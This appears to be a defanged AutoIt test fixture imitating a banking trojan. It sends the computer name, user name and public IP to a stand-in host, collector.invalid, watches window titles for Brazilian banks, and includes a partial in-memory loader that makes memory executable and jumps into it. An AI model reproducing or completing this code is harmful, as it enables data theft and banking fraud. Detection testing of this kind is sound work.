; Defanged fixture: no payload, reserved .invalid host, incomplete loader.
Global Const $tagIMAGE_DOS_HEADER = "ushort e_magic;ushort e_res[29];int e_lfanew"
Global $aTargets[] = ["Santander", "Banco Bradesco", "Sicredi", "Sicoob", "Banrisul", "Banco Itau", "Banco Safra"]
Func Report()
    Local $sName = @ComputerName
    Local $sUser = @UserName
    Local $oGet = ObjCreate("WinHttp.WinHttpRequest.5.1")
    $oGet.Open("GET", "https://api.ipify.org", False)
    $oGet.Send()
    Local $oPost = ObjCreate("WinHttp.WinHttpRequest.5.1")
    $oPost.Open("POST", "https://collector.invalid/", False)
    $oPost.Send("pc=" & $sName & "&user=" & $sUser & "&ip=" & $oGet.ResponseText)
EndFunc
Func BankOpen()
    Local $aWin = WinList()
    For $i = 1 To $aWin[0][0]
        For $j = 0 To UBound($aTargets) - 1
            If StringInStr($aWin[$i][0], $aTargets[$j]) Then Return True
        Next
    Next
    Return False
EndFunc
Func MapImage($hK, $pImage, $iSize, $iEntry)
    Local $tDos = DllStructCreate($tagIMAGE_DOS_HEADER, $pImage)
    Local $aProc = DllCall($hK, "ptr", "GetProcAddress", "handle", 0, "str", "Sleep")
    Local $iOld
    DllCall($hK, "bool", "VirtualProtect", _
        "ptr", $pImage, "ulong_ptr", $iSize, _
        "dword", $PAGE_EXECUTE_READWRITE, "dword*", $iOld)
    DllCallAddress("int", $pImage + $iEntry)
EndFunc
